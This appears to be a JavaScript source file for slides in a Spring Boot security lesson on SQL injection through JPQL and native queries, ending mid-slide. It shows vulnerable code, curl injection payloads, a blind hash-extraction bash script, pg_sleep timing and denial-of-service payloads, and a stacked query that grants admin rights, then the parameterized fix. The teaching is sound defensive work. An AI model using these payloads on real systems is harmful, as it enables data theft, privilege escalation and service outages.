/**
 * sb-10-3 — Spring Boot · Chapter 10 · Lesson 10.3 "Injection in JPQL and native queries".
 * Source: ngu-canh/bai-web.html (labflow.DemoApp, Spring Boot 4.1.2, Hibernate 7.4.13.Final, PostgreSQL 16.15, Node 22 + pg).
 */
import { lamDeck, sql, java, js, term, bang, two, box, cards, icards, iconSvg, steps, kw, vsd, flow, c } from './_sb-chung.mjs';

export const deck = {
  key: 'sb-10-3',
  code: 'SB 10.3',
  title: 'Injection in JPQL and native queries',
  sub: 'JPQL concatenation · blind extraction · pg_sleep DoS · ORDER BY · allow-lists',
};

/* SVG 1 (Slide 3): Bank clerk template read aloud vs sealed envelope. */
const bankVaultSvg = () => `<svg viewBox="0 0 1110 326" width="1110" height="326" font-family="Arial">
  <defs>
    <marker id="arR" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker>
    <marker id="arG" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#2f7d4f"/></marker>
  </defs>
  <rect x="4" y="4" width="1102" height="150" rx="14" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="24" y="32" font-size="18" font-weight="800" fill="#a52a1d">✗  OPEN TEMPLATE (String concatenation)</text>
  <rect x="24" y="46" width="236" height="92" rx="10" fill="#fff" stroke="#c0392b" stroke-width="2"/>
  <text x="142" y="74" text-anchor="middle" font-size="18" font-weight="800" fill="#333">Customer writes</text>
  <text x="142" y="102" text-anchor="middle" font-size="16" font-family="Menlo,monospace" fill="#c0392b">"123, and every</text>
  <text x="142" y="124" text-anchor="middle" font-size="16" font-family="Menlo,monospace" fill="#c0392b">other folder"</text>
  <line x1="264" y1="92" x2="310" y2="92" stroke="#c0392b" stroke-width="3" marker-end="url(#arR)"/>
  <rect x="318" y="46" width="444" height="92" rx="10" fill="#fff" stroke="#c0392b" stroke-width="2"/>
  <text x="540" y="74" text-anchor="middle" font-size="18" font-weight="800" fill="#333">Clerk reads template aloud</text>
  <text x="540" y="102" text-anchor="middle" font-size="16" fill="#404040">"Give folder of account <tspan font-weight="800" fill="#c0392b">123, and every</tspan></text>
  <text x="540" y="124" text-anchor="middle" font-size="16" font-weight="800" fill="#c0392b">other folder"</text>
  <line x1="766" y1="92" x2="812" y2="92" stroke="#c0392b" stroke-width="3" marker-end="url(#arR)"/>
  <rect x="820" y="46" width="266" height="92" rx="10" fill="#c0392b" fill-opacity=".12" stroke="#c0392b" stroke-width="2"/>
  <text x="953" y="78" text-anchor="middle" font-size="19" font-weight="800" fill="#a52a1d">Vault keeper obeys</text>
  <text x="953" y="112" text-anchor="middle" font-size="18" font-weight="700" fill="#c0392b">Hands over ALL folders!</text>

  <rect x="4" y="170" width="1102" height="150" rx="14" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="24" y="198" font-size="18" font-weight="800" fill="#1f6b40">✓  SEALED ENVELOPE (Bind parameter)</text>
  <rect x="24" y="212" width="236" height="92" rx="10" fill="#fff" stroke="#2f7d4f" stroke-width="2"/>
  <text x="142" y="238" text-anchor="middle" font-size="18" font-weight="800" fill="#333">Same input, sealed</text>
  <rect x="52" y="250" width="180" height="46" rx="6" fill="#eef4fa" stroke="#336791" stroke-width="2"/>
  <path d="M52,252 L142,269 L232,252" fill="none" stroke="#336791" stroke-width="2"/>
  <text x="142" y="289" text-anchor="middle" font-size="16" font-weight="700" fill="#245077">VALUE ONLY</text>
  <line x1="264" y1="258" x2="310" y2="258" stroke="#2f7d4f" stroke-width="3" marker-end="url(#arG)"/>
  <rect x="318" y="212" width="444" height="92" rx="10" fill="#fff" stroke="#2f7d4f" stroke-width="2"/>
  <text x="540" y="240" text-anchor="middle" font-size="18" font-weight="800" fill="#333">Fixed instruction + sealed envelope</text>
  <text x="540" y="268" text-anchor="middle" font-size="16" fill="#404040">"Give folder of account <tspan font-weight="800" fill="#245077">[sealed envelope]</tspan>"</text>
  <text x="540" y="292" text-anchor="middle" font-size="16" fill="#1f6b40">Never read out as part of the instruction</text>
  <line x1="766" y1="258" x2="812" y2="258" stroke="#2f7d4f" stroke-width="3" marker-end="url(#arG)"/>
  <rect x="820" y="212" width="266" height="92" rx="10" fill="#2f7d4f" fill-opacity=".12" stroke="#2f7d4f" stroke-width="2"/>
  <text x="953" y="244" text-anchor="middle" font-size="19" font-weight="800" fill="#1f6b40">Vault keeper checks</text>
  <text x="953" y="274" text-anchor="middle" font-size="17" fill="#333">No such account name</text>
  <text x="953" y="296" text-anchor="middle" font-size="17" font-weight="800" fill="#1f6b40">→ 0 folders leaked</text>
</svg>`;

/* SVG 2 (Slide 4): How injection travels through JPA vs PreparedStatement. */
const jpaFlowSvg = () => {
  const bx = (x, y, t, s1, s2, m) =>
    `<rect x="${x}" y="${y}" width="246" height="96" rx="12" fill="${m}" fill-opacity=".09" stroke="${m}" stroke-width="2.5"/>` +
    `<text x="${x + 123}" y="${y + 30}" text-anchor="middle" font-size="19" font-weight="800" fill="${m}">${t}</text>` +
    `<text x="${x + 123}" y="${y + 56}" text-anchor="middle" font-size="16" fill="#333">${s1}</text>` +
    `<text x="${x + 123}" y="${y + 79}" text-anchor="middle" font-size="16" fill="#555">${s2}</text>`;
  const ar = (x1, x2, y, id, m) => `<line x1="${x1}" y1="${y}" x2="${x2}" y2="${y}" stroke="${m}" stroke-width="3" marker-end="url(#${id})"/>`;
  return `<svg viewBox="0 0 1110 295" width="1110" height="295" font-family="Arial">
    <defs>
      <marker id="jR" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker>
      <marker id="jG" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#2f7d4f"/></marker>
    </defs>
    <text x="8" y="24" font-size="18" font-weight="800" fill="#a52a1d">✗  Concatenated JPQL — input becomes JPQL first, then SQL</text>
    ${bx(4, 36, '1. HTTP Param', "PENDING' or '1'='1", 'untrusted URL input', '#c0392b')}
    ${ar(254, 286, 84, 'jR', '#c0392b')}
    ${bx(290, 36, '2. Java String +', 'glued into JPQL string', 'code + data mixed', '#c0392b')}
    ${ar(540, 572, 84, 'jR', '#c0392b')}
    ${bx(576, 36, '3. Hibernate Parser', 'parses injected OR', 'generates widened SQL', '#b85a2b')}
    ${ar(826, 858, 84, 'jR', '#c0392b')}
    ${bx(862, 36, '4. PostgreSQL', 'executes OR true', 'leaks ALL 30 rows', '#c0392b')}

    <text x="8" y="172" font-size="18" font-weight="800" fill="#1f6b40">✓  Parameterized JPQL — structure locked before value arrives</text>
    ${bx(4, 184, '1. HTTP Param', "PENDING' or '1'='1", 'same attack string', '#336791')}
    ${ar(254, 286, 232, 'jG', '#2f7d4f')}
    ${bx(290, 184, '2. Fixed JPQL', 'where b.status = :st', 'syntax cannot change', '#2f7d4f')}
    ${ar(540, 572, 232, 'jG', '#2f7d4f')}
    ${bx(576, 184, '3. PreparedStatement', 'SQL &amp; value sent', 'in separate channels', '#336791')}
    ${ar(826, 858, 232, 'jG', '#2f7d4f')}
    ${bx(862, 184, '4. PostgreSQL', 'literal text compare', 'returns 0 rows', '#2f7d4f')}
  </svg>`;
};

/* SVG 3 (Slide 6): Operator precedence AND vs OR. */
const precedenceSvg = () => `<svg viewBox="0 0 1110 172" width="1110" height="172" font-family="Arial">
  <defs><marker id="pA" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker></defs>
  <rect x="6" y="14" width="486" height="106" rx="12" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="249" y="54" text-anchor="middle" font-size="18" font-family="Menlo,monospace" font-weight="700" fill="#245077">( s.studentCode = 'SE180123'</text>
  <text x="249" y="88" text-anchor="middle" font-size="18" font-family="Menlo,monospace" font-weight="700" fill="#245077">AND  b.status = 'PENDING' )</text>
  <text x="249" y="152" text-anchor="middle" font-size="18" fill="#245077" font-weight="700">AND binds tighter → Lan's 1 row</text>

  <rect x="514" y="40" width="76" height="54" rx="10" fill="#c0392b"/>
  <text x="552" y="75" text-anchor="middle" font-size="24" font-weight="800" fill="#fff">OR</text>

  <rect x="612" y="14" width="212" height="106" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="718" y="60" text-anchor="middle" font-size="24" font-family="Menlo,monospace" font-weight="800" fill="#c0392b">'1' = '1'</text>
  <text x="718" y="96" text-anchor="middle" font-size="18" font-weight="700" fill="#a52a1d">ALWAYS TRUE</text>
  <text x="718" y="152" text-anchor="middle" font-size="18" fill="#a52a1d" font-weight="700">injected by 1 quote</text>

  <line x1="830" y1="67" x2="878" y2="67" stroke="#b85a2b" stroke-width="3.5" marker-end="url(#pA)"/>

  <rect x="886" y="14" width="218" height="106" rx="12" fill="#fff3c4" stroke="#e08a1e" stroke-width="3"/>
  <text x="995" y="58" text-anchor="middle" font-size="25" font-weight="800" fill="#b85a2b">30 bookings</text>
  <text x="995" y="94" text-anchor="middle" font-size="20" font-weight="700" fill="#404040">25 students</text>
  <text x="995" y="152" text-anchor="middle" font-size="18" fill="#b85a2b" font-weight="700">entire table leaked</text>
</svg>`;

/* SVG 4 (Slide 8): Blind binary-search ASCII extraction. */
const blindSvg = () => `<svg viewBox="0 0 1110 214" width="1110" height="214" font-family="Arial">
  <defs><marker id="bA" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker></defs>
  <rect x="6" y="8" width="346" height="198" rx="12" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="179" y="38" text-anchor="middle" font-size="19" font-weight="800" fill="#245077">1. Ask 1 yes/no question</text>
  <text x="24" y="74" font-size="16" font-family="Menlo,monospace" fill="#333">exists (select a.id</text>
  <text x="24" y="100" font-size="16" font-family="Menlo,monospace" fill="#333">  from Account a</text>
  <text x="24" y="126" font-size="16" font-family="Menlo,monospace" fill="#333">  where a.username='admin'</text>
  <text x="24" y="152" font-size="16" font-family="Menlo,monospace" fill="#b85a2b">  and function('ascii',</text>
  <text x="24" y="178" font-size="16" font-family="Menlo,monospace" fill="#b85a2b">    substr(hash,i,1)) &gt; mid)</text>

  <line x1="356" y1="107" x2="386" y2="107" stroke="#b85a2b" stroke-width="3" marker-end="url(#bA)"/>

  <rect x="394" y="8" width="336" height="198" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="562" y="38" text-anchor="middle" font-size="19" font-weight="800" fill="#b85a2b">2. Binary-search ASCII</text>
  <rect x="422" y="56" width="140" height="32" fill="#eef4fa" stroke="#336791" stroke-width="2"/>
  <rect x="562" y="56" width="140" height="32" fill="#fff3c4" stroke="#e08a1e" stroke-width="2"/>
  <line x1="562" y1="48" x2="562" y2="96" stroke="#c0392b" stroke-width="3"/>
  <text x="450" y="78" text-anchor="middle" font-size="16" font-weight="700" fill="#245077">32</text>
  <text x="562" y="116" text-anchor="middle" font-size="16" font-weight="800" fill="#c0392b">mid</text>
  <text x="674" y="78" text-anchor="middle" font-size="16" font-weight="700" fill="#b85a2b">126</text>
  <text x="562" y="144" text-anchor="middle" font-size="16" fill="#1f6b40" font-weight="700">rows returned → lo = mid + 1</text>
  <text x="562" y="168" text-anchor="middle" font-size="16" fill="#a52a1d" font-weight="700">empty []      → hi = mid</text>
  <text x="562" y="192" text-anchor="middle" font-size="16" fill="#555">~7 requests per character</text>

  <line x1="734" y1="107" x2="764" y2="107" stroke="#b85a2b" stroke-width="3" marker-end="url(#bA)"/>

  <rect x="772" y="8" width="332" height="198" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="938" y="38" text-anchor="middle" font-size="19" font-weight="800" fill="#a52a1d">3. Full 68-char hash</text>
  ${['{', 'b', 'c', 'r', 'y', 'p', 't', '}'].map((ch, i) =>
    `<rect x="${794 + i * 36}" y="58" width="32" height="42" rx="5" fill="#fff" stroke="#c0392b" stroke-width="2"/>` +
    `<text x="${810 + i * 36}" y="86" text-anchor="middle" font-size="20" font-family="Menlo,monospace" font-weight="800" fill="#c0392b">${ch}</text>`).join('')}
  <text x="938" y="136" text-anchor="middle" font-size="21" font-weight="800" fill="#c0392b">483 requests · 6.07 s</text>
  <text x="938" y="168" text-anchor="middle" font-size="16" fill="#555">Identical to PostgreSQL</text>
  <text x="938" y="192" text-anchor="middle" font-size="16" fill="#555">→ offline bcrypt cracking</text>
</svg>`;

/* SVG 5 (Slide 10): Measured timing oracle & 60s DoS bars. */
const timingSvg = () => `<svg viewBox="0 0 1110 206" width="1110" height="206" font-family="Arial">
  <line x1="330" y1="12" x2="330" y2="174" stroke="#bfbfbf" stroke-width="2"/>
  <line x1="330" y1="174" x2="1080" y2="174" stroke="#bfbfbf" stroke-width="2"/>
  ${[0, 15, 30, 45, 60].map((sec, i) => {
    const x = 330 + i * 175;
    return `<line x1="${x}" y1="174" x2="${x}" y2="181" stroke="#888" stroke-width="2"/>` +
      `<text x="${x}" y="199" text-anchor="middle" font-size="16" fill="#666">${sec}s</text>`;
  }).join('')}

  <text x="316" y="44" text-anchor="end" font-size="19" font-weight="700" fill="#1f6b40">Normal query</text>
  <rect x="330" y="20" width="6" height="34" rx="3" fill="#2f7d4f"/>
  <text x="348" y="44" font-size="18" font-weight="700" fill="#1f6b40">0.07 s  (baseline)</text>

  <text x="316" y="98" text-anchor="end" font-size="19" font-weight="700" fill="#b85a2b">b.id = 1 and pg_sleep(2)</text>
  <rect x="330" y="74" width="24" height="34" rx="4" fill="#e08a1e"/>
  <text x="366" y="98" font-size="18" font-weight="700" fill="#b85a2b">2.04 s  — 1 row × 2 s (YES timing signal)</text>

  <text x="316" y="152" text-anchor="end" font-size="19" font-weight="700" fill="#c0392b">No b.id = 1 guard</text>
  <rect x="330" y="128" width="700" height="34" rx="5" fill="#c0392b"/>
  <text x="680" y="152" text-anchor="middle" font-size="19" font-weight="800" fill="#fff">60.07 s  — 30 rows × 2 s (holds 1 DB connection for a full minute!)</text>
</svg>`;

/* SVG 6 (Slide 12): Sequence diagram — why HTTP 500 still committed UPDATE. */
const autoCommitSvg = () => `<svg viewBox="0 0 1110 330" width="1110" height="330" font-family="Arial">
  <defs>
    <marker id="sqB" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#336791"/></marker>
    <marker id="sqR" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker>
  </defs>
  <rect x="20" y="6" width="270" height="50" rx="10" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="155" y="29" text-anchor="middle" font-size="19" font-weight="800" fill="#245077">Spring Controller</text>
  <text x="155" y="49" text-anchor="middle" font-size="16" fill="#555">no @Transactional</text>

  <rect x="420" y="6" width="270" height="50" rx="10" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="555" y="29" text-anchor="middle" font-size="19" font-weight="800" fill="#b85a2b">PostgreSQL JDBC</text>
  <text x="555" y="49" text-anchor="middle" font-size="16" fill="#555">42.7.14 · auto-commit ON</text>

  <rect x="820" y="6" width="270" height="50" rx="10" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="955" y="29" text-anchor="middle" font-size="19" font-weight="800" fill="#1f6b40">PostgreSQL 16</text>
  <text x="955" y="49" text-anchor="middle" font-size="16" fill="#555">bookings + accounts</text>

  <line x1="155" y1="56" x2="155" y2="322" stroke="#bfbfbf" stroke-width="2" stroke-dasharray="6 5"/>
  <line x1="555" y1="56" x2="555" y2="322" stroke="#bfbfbf" stroke-width="2" stroke-dasharray="6 5"/>
  <line x1="955" y1="56" x2="955" y2="322" stroke="#bfbfbf" stroke-width="2" stroke-dasharray="6 5"/>

  <line x1="155" y1="100" x2="945" y2="100" stroke="#336791" stroke-width="3" marker-end="url(#sqB)"/>
  <rect x="210" y="71" width="690" height="24" rx="4" fill="#fff"/>
  <text x="555" y="89" text-anchor="middle" font-size="17" font-family="Menlo,monospace" font-weight="700" fill="#245077">1. SELECT … ORDER BY start_at; UPDATE accounts SET role='ADMIN' …</text>

  <rect x="765" y="118" width="336" height="44" rx="8" fill="#eef4fa" stroke="#336791" stroke-width="2"/>
  <text x="933" y="146" text-anchor="middle" font-size="17" font-weight="700" fill="#245077">2. SELECT runs → ResultSet #1</text>

  <rect x="740" y="176" width="364" height="68" rx="10" fill="#fdf0ee" stroke="#c0392b" stroke-width="3"/>
  <text x="922" y="204" text-anchor="middle" font-size="18" font-weight="800" fill="#a52a1d">3. UPDATE runs (auto-commit ON)</text>
  <text x="922" y="230" text-anchor="middle" font-size="19" font-weight="800" fill="#c0392b">COMMITTED!  SE180123 = ADMIN</text>

  <line x1="955" y1="286" x2="165" y2="286" stroke="#c0392b" stroke-width="3.5" marker-end="url(#sqR)"/>
  <rect x="245" y="255" width="620" height="25" rx="4" fill="#fff"/>
  <text x="555" y="274" text-anchor="middle" font-size="18" font-weight="800" fill="#c0392b">4. JDBC throws "Multiple ResultSets…" → HTTP 500 (too late!)</text>
  <rect x="270" y="294" width="570" height="22" rx="4" fill="#fff"/>
  <text x="555" y="310" text-anchor="middle" font-size="17" fill="#555">An error response is NOT proof that the database stayed untouched</text>
</svg>`;

/* Crisp 24x24 thin-line SVG icons for icards. */
const icoLock = iconSvg('<rect x="5" y="11" width="14" height="10" rx="2"/><path d="M8 11V7a4 4 0 0 1 8 0v4"/>', '#2f7d4f');
const icoList = iconSvg('<path d="M9 6h11M9 12h11M9 18h11"/><path d="M4 6l1 1 2-2M4 12l1 1 2-2M4 18l1 1 2-2"/>', '#336791');
const icoSearch = iconSvg('<circle cx="11" cy="11" r="7"/><path d="M20 20l-3.5-3.5"/>', '#b85a2b');
const icoAlert = iconSvg('<path d="M12 3l9 16H3z"/><path d="M12 9v4M12 16h.01"/>', '#c0392b');
const icoFile = iconSvg('<path d="M14 3H6a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V9z"/><path d="M14 3v6h6M8 13h8M8 17h5"/>', '#e08a1e');
const icoShield = iconSvg('<path d="M12 3l8 4v5c0 5-3.5 8-8 9-4.5-1-8-4-8-9V7z"/><path d="M9 12l2 2 4-4"/>', '#336791');

export const slides = lamDeck({ chuong: "Chapter 10 — The hacker's view", bai: '10.3' }, [
  {
    cover: true,
    t: 'Injection in JPQL<br>and native queries',
    sub: 'Why JPA alone does not stop SQL injection —<br>one quote, blind extraction, pg_sleep, and ORDER BY.',
  },

  {
    t: 'What you will get from this lesson',
    body: `
${flow([
  { t: '1. Mental model', s: 'bank vault &amp; JPA flow', mau: '#336791' },
  { t: '2. Five exploits', s: 'quote, blind, sleep, 500', mau: '#c0392b' },
  { t: '3. Clean fix', s: 'bind + column allow-list', mau: '#2f7d4f' },
  { t: '4. Beyond lab', s: 'Sort, MOVEit &amp; Node.js', mau: '#b85a2b' },
], { h: 114, fs: 21 })}
<ul>
<li>Why <b>“we use JPA”</b> does not stop SQL injection</li>
<li>Five live LabFlow exploits: quote, lexer drop, blind hash, ${c('pg_sleep')}, ${c('ORDER BY')}</li>
<li>Why an <b>HTTP 500</b> can still commit a write (<b>auto-commit</b>)</li>
<li>The clean fix: <b>bind parameters</b> + <b>identifier allow-lists</b></li>
<li>Spring Data ${c('Sort')}, <b>MOVEit 2023</b>, and <b>Node.js ${c('pg')} / Prisma</b></li>
</ul>
${box('The myth we break', 'Glue user input into a JPQL string and input becomes <b>code</b> — in JPQL first, then in SQL.', 'do2')}`,
  },

  {
    t: 'Everyday example first: the bank clerk & the vault',
    body: `
${bankVaultSvg()}
${two(
  box('The flaw is the template', 'The vault keeper only obeys what is read aloud. Gluing untrusted input into the template turns <b>data into instructions</b>.', 'do2'),
  box('A parameter = sealed envelope', 'Your input travels in a <b>sealed envelope</b> — handed over strictly as a <b>value</b>, never read out as part of the command.', 'xanh'),
)}`,
  },

  {
    t: 'How injection travels through JPA',
    body: `
<div style="display:flex;gap:14px;flex-wrap:wrap">${kw('Injection', 'untrusted input parsed as query code, not data')}${kw('JPQL / HQL', 'object query language → translated to SQL')}</div>
${jpaFlowSvg()}
${box('PreparedStatement vs Statement', '<b>PreparedStatement</b> sends parameters separately from the SQL text (and can reuse the execution plan); <b>Statement</b> or string concatenation mixes code and data.', 'lam')}`,
  },

  {
    t: 'The vulnerable LabFlow endpoints',
    body: `
${java(`@GetMapping("/bookings/search")
List<BookingView> tim(@RequestParam String status, Authentication a) {
  String q = BookingRepository.VIEW + "where s.studentCode = '"
      + a.getName() + "' and b.status = '" + status + "'";
  return em.createQuery(q, BookingView.class).getResultList();
}

@GetMapping("/bookings/mine")
List<?> cuaToi(@RequestParam(defaultValue = "start_at") String sort, Authentication a) {
  String q = "select b.id, l.code, b.start_at, b.status from bookings b "
      + "join labs l on l.id = b.lab_id join students s on s.id = b.student_id "
      + "where s.student_code = :me order by " + sort;
  return em.createNativeQuery(q).setParameter("me", a.getName()).getResultList();
}`, { sm: true, hl: [3, 4, 12] })}
${two(
  box('Bug 1: JPQL concatenation', `${c('a.getName()')} comes from the verified token (trusted), but ${c('status')} comes straight from the URL and is glued into JPQL.`, 'do2'),
  box('Bug 2: Native ORDER BY', `${c(':me')} is a real bind parameter — yet ${c('sort')} is concatenated because “you cannot bind a column name”.`, ''),
)}`,
  },

  {
    t: 'Experiment 1: one quote leaks every booking',
    body: `
${term(`$ curl -G /v0/bookings/search --data-urlencode "status=PENDING" -H "Authorization: Bearer $LAN" | jq length
1
$ curl -G /v0/bookings/search --data-urlencode "status=PENDING' or '1'='1" ... | jq length
30
  sinh viên khác nhau: 25
[v0] JPQL: where s.studentCode = 'SE180123' and b.status = 'PENDING' or '1'='1'`, { sm: true, hl: [4, 6] })}
${precedenceSvg()}
${box('Why it worked', `${c('AND')} binds tighter than ${c('OR')}, so the condition becomes <b>(mine AND pending) OR true</b> — every row of the table: 30 bookings of 25 students instead of Lan’s 1.`, 'do2')}`,
  },

  {
    t: 'Experiment 2: probing & the ANTLR lexer surprise',
    body: `
${term(`$ curl -G /v0/bookings/search --data-urlencode "status=PENDING'"
[{"id":25,"labCode":"NET-02","studentCode":"SE180123","startAt":"2030-03-03T08:00:00",…}]  → HTTP 200

$ curl -G /v0/bookings/search --data-urlencode "status=PEN'DING"
{"timestamp":"2026-11-20T03:29:47.838Z","status":500,"error":"Internal Server Error",…}    → HTTP 500
# app log:
line 1:203 token recognition error at: '''
org.hibernate.query.SyntaxException: At 1:199 and token 'DING', extraneous input 'DING' expecting <EOF>
  [… where s.studentCode = 'SE180123' and b.status = 'PEN'DING']`, { sm: true, hl: [2, 5, 8, 9] })}
${two(
  box("Trailing quote (PENDING') → HTTP 200", `<p style="margin:0;font-size:20px">Hibernate’s ANTLR lexer logs ${c('token recognition error')} and <b>silently drops</b> the dangling quote.</p><p style="margin:6px 0 0;font-size:20px">A scanner looking only for 500s would falsely call this endpoint <b>safe</b>.</p>`, ''),
  box("Middle quote (PEN'DING) → HTTP 500", `<p style="margin:0;font-size:20px">The log prints the <b>full query</b> with user input inside.</p><p style="margin:6px 0 0;font-size:20px">Keep ${c('server.error.include-message=never')} (default) — turning it on hands attackers your query structure.</p>`, 'do2'),
)}`,
  },

  {
    t: "Experiment 3: blind read of admin's password hash",
    body: `
<p style="margin:0;font-size:22px">JPQL can query <b>any entity</b> in the persistence unit — including ${c('Account')}. Returning <b>rows</b> vs ${c('[]')} is enough for a 1-bit <b>yes/no oracle</b>.</p>
${blindSvg()}
${term(`$ time bash rut.sh
độ dài: 68
rút được: {bcrypt}$2a$10$NzJBryYM.lxN5qygF94Y4.MEz.PthcMRs4WHeZLVvTWNF.PGa50/6
số request: 483          (real 0m6.070s)
$ psql -c "select password_hash from accounts where username = 'admin'"
{bcrypt}$2a$10$NzJBryYM.lxN5qygF94Y4.MEz.PthcMRs4WHeZLVvTWNF.PGa50/6`, { sm: true, hl: [3, 6] })}`,
  },

  {
    t: 'Inside rut.sh: how the blind script works',
    body: `
${sql(`dung() { n=$((n+1)); [[ $(curl -s -G $H/v0/bookings/search -H "Authorization: Bearer $LAN" \\
  --data-urlencode "status=x' or exists (select a.id from Account a \\
  where a.username = 'admin' and $1) or 'a'='b") != "[]" ]]; }
for k in $(seq 40 80); do dung "length(a.passwordHash) = $k" && { len=$k; break; }; done
kq=""; for i in $(seq 1 $len); do lo=32; hi=126
  while (( lo < hi )); do mid=$(( (lo + hi) / 2 ))
    if dung "function('ascii', substring(a.passwordHash, $i, 1)) > $mid"; then
      lo=$((mid + 1)); else hi=$mid; fi
  done
  kq+=$(printf "\\\\x$(printf %x $lo)"); done`, { lang: 'bash', sm: true, hl: [2, 3, 4, 7] })}
${steps([
  `<b>Boolean oracle ${c('dung()')}</b>: injects ${c('exists (select a.id from Account a …)')} and tests whether the response is non-empty (${c('!= "[]"')}).`,
  `<b>Find length, then binary-search ASCII</b>: calls PostgreSQL ${c('ascii()')} via Hibernate’s ${c("function('ascii', …)")} — 68 chars extracted in <b>483 requests (6.07 s)</b>.`,
  `<b>What happens next</b>: the attacker never saw ${c('Account')} in JSON, yet owns the exact ${c('{bcrypt}')} hash for offline cracking (Lesson 9.2).`,
])}`,
  },

  {
    t: 'Experiment 4: timing oracle & 60-second DoS',
    body: `
${term(`# 4. Timing proof: sleep only when condition is true
$ curl -G /v0/bookings/search --data-urlencode \\
  "status=x' or (b.id = 1 and function('pg_sleep', 2) is null) or 'a'='b"
[]   →  HTTP 200 · 2.042343s`, { sm: true, hl: [4] })}
${timingSvg()}
${two(
  box('When even yes/no disappears', `Even if the body is always ${c('[]')}, ${c("function('pg_sleep', 2)")} turns <b>response time</b> into the signal: <b>2.04 s</b> means “true”.`, 'lam'),
  box('Injection = Denial of Service', `Without the ${c('b.id = 1')} guard, sleep runs once per row (<b>60.07 s</b> for 30 rows). A handful of requests saturate every DB connection in the pool.`, 'do2'),
)}`,
  },

  {
    t: 'Experiment 5: native ORDER BY & stacked UPDATE',
    body: `
${term(`# 1. Normal sort
$ curl -G /v0/bookings/mine --data-urlencode "sort=start_at"
[[25,"NET-02","2030-03-03T08:00:00","PENDING"]]                      → HTTP 200 · 0.065785s
# 2. CASE + subquery + pg_sleep(2) inside ORDER BY
$ curl -G /v0/bookings/mine --data-urlencode "sort=(case when (select substr(password_hash,1,8)
  from accounts where username='admin')='{bcrypt}' then (select 1 from pg_sleep(2)) else 0 end)"
[[25,"NET-02","2030-03-03T08:00:00","PENDING"]]                      → HTTP 200 · 2.006557s
# 3. Stacked query after semicolon
$ curl -G /v0/bookings/mine --data-urlencode \\
  "sort=start_at; update accounts set role = 'ADMIN' where username = 'SE180123'"
{"status":500,"error":"Internal Server Error","path":"/v0/bookings/mine"}  → HTTP 500 · 0.019622s
$ psql: role của SE180123 = ADMIN`, { sm: true, hl: [7, 11, 12] })}
${two(
  box('1) Blind SQLi inside ORDER BY', `${c('ORDER BY')} accepts full SQL expressions: a ${c('CASE')} subquery slept <b>2.007 s</b> to confirm ${c('{bcrypt}')} — binding ${c(':me')} did not protect it.`, ''),
  box('2) HTTP 500, yet Lan is ADMIN!', `Appending ${c("; update accounts set role = 'ADMIN' …")} returned <b>HTTP 500</b> in 0.02 s — yet PostgreSQL now has ${c('SE180123 = ADMIN')}.`, 'do2'),
)}`,
  },

  {
    t: 'Why an HTTP 500 still promoted Lan to ADMIN',
    body: `
${autoCommitSvg()}
${two(
  box('Least privilege alone is not enough', `A DML-only database account (Lesson 8.3) blocks ${c('DROP TABLE')}, <b>not</b> ${c('UPDATE')}. Least privilege limits blast radius — it never replaces parameters.`, ''),
  box('Two habits to adopt', `1) Put writes inside ${c('@Transactional')} so failed requests roll back. 2) After a suspicious 500 on a query endpoint, <b>check the data</b>.`, 'xanh'),
)}`,
  },

  {
    t: 'The fix: bind parameters + identifier allow-list',
    body: `
${java(`@RestController class TimKiem {
  static final Set<String> TRANG_THAI = Set.of("PENDING", "APPROVED", "CANCELLED");
  static final Map<String, String> COT = Map.of("start","b.startAt", "lab","l.code", "status","b.status");
  @GetMapping("/bookings/search")
  List<BookingView> tim(@RequestParam String status, @RequestParam(defaultValue="start") String sort,
                        @RequestParam(defaultValue="asc") String dir, Authentication a) {
    if (!TRANG_THAI.contains(status)) throw new ResponseStatusException(HttpStatus.BAD_REQUEST, …);
    String cot = COT.get(sort);
    if (cot == null) throw new ResponseStatusException(HttpStatus.BAD_REQUEST, …);
    String huong = dir.equalsIgnoreCase("desc") ? "desc" : "asc";
    return em.createQuery(BookingRepository.VIEW + "where s.studentCode = :me and b.status = :st "
      + "order by " + cot + " " + huong + ", b.id", BookingView.class)
      .setParameter("me", a.getName()).setParameter("st", status).getResultList();
  } }`, { sm: true, hl: [2, 3, 7, 8, 10, 11, 13] })}
${two(
  box('Values → bind parameters', `${c(':me')} and ${c(':st')} travel separately from query text; quotes become harmless text. Enum validation rejects probes early with <b>400</b>.`, 'xanh'),
  box('Identifiers → server allow-list', `Client chooses a key (${c('start')}, ${c('lab')}, ${c('status')}); server maps to its own column + ${c('asc')}/${c('desc')}. Optional filters? Use <b>Criteria API</b> or <b>Specifications</b>.`, 'lam'),
)}`,
  },

  {
    t: 'Verifying the fix & common traps',
    body: `
${term(`# 6. Fixed version: parameters + column allow-list
